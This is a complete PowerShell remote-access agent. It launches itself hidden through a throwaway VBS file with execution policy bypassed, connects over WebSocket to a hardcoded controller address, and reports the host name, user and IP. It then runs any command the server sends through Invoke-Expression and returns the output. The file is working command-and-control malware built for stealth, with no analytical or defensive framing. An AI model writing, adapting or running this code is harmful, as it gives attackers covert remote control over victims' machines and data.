param(
    [string]$HostName = "192.168.220.128",
    [int]$Port        = 9000,
    [string]$Path     = "/ws",
    [switch]$Detached
)

# =====================================================================
# DETACHED AGENT MODE - silent WebSocket client
# =====================================================================
if ($Detached) {

    $logPath = Join-Path $env:TEMP "agent_detached.log"
    function Log([string]$m) {
        try {
            ("{0} [{1}] {2}" -f (Get-Date).ToString("s"), $PID, $m) |
                Out-File -FilePath $logPath -Append -Encoding ASCII
        } catch { }
    }

    Log "detached agent starting; args: host=$HostName port=$Port path=$Path"

    $url = "ws://${HostName}:${Port}${Path}"
    $cts = [System.Threading.CancellationTokenSource]::new()
    $ws  = [System.Net.WebSockets.ClientWebSocket]::new()

    function Send-Ws {
        param($Client, [string]$Text, $Token)
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($Text)
        $seg   = [System.ArraySegment[byte]]::new($bytes)
        $null = $Client.SendAsync($seg,
            [System.Net.WebSockets.WebSocketMessageType]::Text,
            $true, $Token).GetAwaiter().GetResult()
    }

    function Receive-Ws {
        param($Client, $Token, [int]$BufSize = 16384)
        $buffer = [byte[]]::new($BufSize)
        $stream = [System.IO.MemoryStream]::new()
        while ($true) {
            $seg  = [System.ArraySegment[byte]]::new($buffer)
            try {
                $recv = $Client.ReceiveAsync($seg, $Token).GetAwaiter().GetResult()
            } catch { return $null }
            if ($recv.MessageType -eq [System.Net.WebSockets.WebSocketMessageType]::Close) {
                return $null
            }
            $stream.Write($buffer, 0, $recv.Count)
            if ($recv.EndOfMessage) {
                return [System.Text.Encoding]::UTF8.GetString($stream.ToArray())
            }
        }
    }

    try {
        $null = $ws.ConnectAsync([Uri]$url, $cts.Token).GetAwaiter().GetResult()
        if ($ws.State -ne 'Open') { Log "connect failed; state=$($ws.State)"; return }
        Log "connected to $url"
    } catch {
        Log "connect threw: $($_.Exception.Message)"
        return
    }

    # Use the interface that routes to the server as our reported IP
    try {
        $selfIp = (Get-NetIPAddress -AddressFamily IPv4 -InterfaceIndex (
            (Find-NetRoute -RemoteIPAddress $HostName).InterfaceIndex
        )).IPAddress
    } catch {
        try {
            $selfIp = (Get-NetIPAddress -AddressFamily IPv4 |
                Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' } |
                Select-Object -First 1).IPAddress
        } catch { $selfIp = $null }
    }

    try {
        Send-Ws $ws (@{
            type = "register"
            host = $env:COMPUTERNAME
            user = $env:USERNAME
            ip   = $selfIp
        } | ConvertTo-Json -Compress) $cts.Token
        Log "registered as $selfIp"
    } catch { Log "register failed: $($_.Exception.Message)" }

    try {
        while ($ws.State -eq 'Open') {
            $text = Receive-Ws $ws $cts.Token
            if ($null -eq $text) { Log "server closed"; break }

            $obj = $null
            try { $obj = $text | ConvertFrom-Json } catch { continue }
            if ($null -eq $obj) { continue }

            switch ($obj.type) {
                "heartbeat" {
                    try {
                        Send-Ws $ws (@{
                            type = "pong"
                            ts   = (Get-Date).ToUniversalTime().ToString("o")
                        } | ConvertTo-Json -Compress) $cts.Token
                    } catch { }
                }
                "command" {
                    $cmd = [string]$obj.cmd
                    $output = ""
                    try {
                        $output = (Invoke-Expression $cmd 2>&1 | Out-String)
                    } catch {
                        $output = "ERROR: " + $_.Exception.Message
                    }
                    try {
                        Send-Ws $ws (@{
                            type = "output"
                            cmd  = $cmd
                            data = $output
                            ts   = (Get-Date).ToUniversalTime().ToString("o")
                        } | ConvertTo-Json -Compress -Depth 4) $cts.Token
                    } catch { }
                }
                "kill" {
                    try {
                        $null = $ws.CloseOutputAsync(
                            [System.Net.WebSockets.WebSocketCloseStatus]::NormalClosure,
                            "bye", $cts.Token).Wait(2000)
                    } catch { }
                    break
                }
            }
        }
    }
    finally {
        try { $ws.Dispose() } catch { }
        try { $cts.Dispose() } catch { }
        Log "detached agent exiting"
    }
    return
}

# =====================================================================
# LAUNCHER MODE - spawn a fully hidden, detached copy of this script
# =====================================================================

$selfPath = $PSCommandPath
if ([string]::IsNullOrWhiteSpace($selfPath)) {
    try { $selfPath = $MyInvocation.MyCommand.Path } catch { }
}
if ([string]::IsNullOrWhiteSpace($selfPath)) {
    Write-Host "ERROR: cannot determine script path (PSCommandPath empty)." -ForegroundColor Red
    exit 1
}
try {
    $selfPath = (Resolve-Path -LiteralPath $selfPath).Path
} catch {
    Write-Host "ERROR: script path does not resolve: $selfPath" -ForegroundColor Red
    exit 1
}
if (-not (Test-Path -LiteralPath $selfPath)) {
    Write-Host "ERROR: script file missing: $selfPath" -ForegroundColor Red
    exit 1
}

$logPath = Join-Path $env:TEMP "agent_detached.log"
try {
    ("{0} [{1}] launcher: self=$selfPath host=$HostName port=$Port" -f
        (Get-Date).ToString("s"), $PID) |
        Out-File -FilePath $logPath -Append -Encoding ASCII
} catch { }

$psArgs = "-NoProfile -NonInteractive -WindowStyle Hidden " +
          "-ExecutionPolicy Bypass -File `"$selfPath`" " +
          "-HostName $HostName -Port $Port -Path $Path -Detached"
$fullCmd = "powershell.exe $psArgs"

$launched = $false

try {
    $vbsEscaped = $fullCmd.Replace('"', '""')
    $vbs = @(
        'Set sh = CreateObject("WScript.Shell")'
        ('sh.Run "' + $vbsEscaped + '", 0, False')
    ) -join "`r`n"

    $vbsPath = Join-Path $env:TEMP ("agent_" + [guid]::NewGuid().ToString("N") + ".vbs")
    [System.IO.File]::WriteAllText($vbsPath, $vbs, [System.Text.Encoding]::ASCII)

    $null = Start-Process -FilePath "wscript.exe" `
                          -ArgumentList @("//B", "//Nologo", "`"$vbsPath`"") `
                          -WindowStyle Hidden -PassThru
    Start-Sleep -Milliseconds 1200
    Remove-Item $vbsPath -Force -ErrorAction SilentlyContinue
    $launched = $true
} catch {
    try {
        ("{0} [{1}] launcher: VBS route failed: {2}" -f
            (Get-Date).ToString("s"), $PID, $_.Exception.Message) |
            Out-File -FilePath $logPath -Append -Encoding ASCII
    } catch { }
}

if (-not $launched) {
    try {
        $psi = [System.Diagnostics.ProcessStartInfo]::new()
        $psi.FileName  = "powershell.exe"
        $psi.Arguments = $psArgs
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow  = $true
        $psi.WindowStyle     = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $null = [System.Diagnostics.Process]::Start($psi)
    } catch { }
}

exit 0
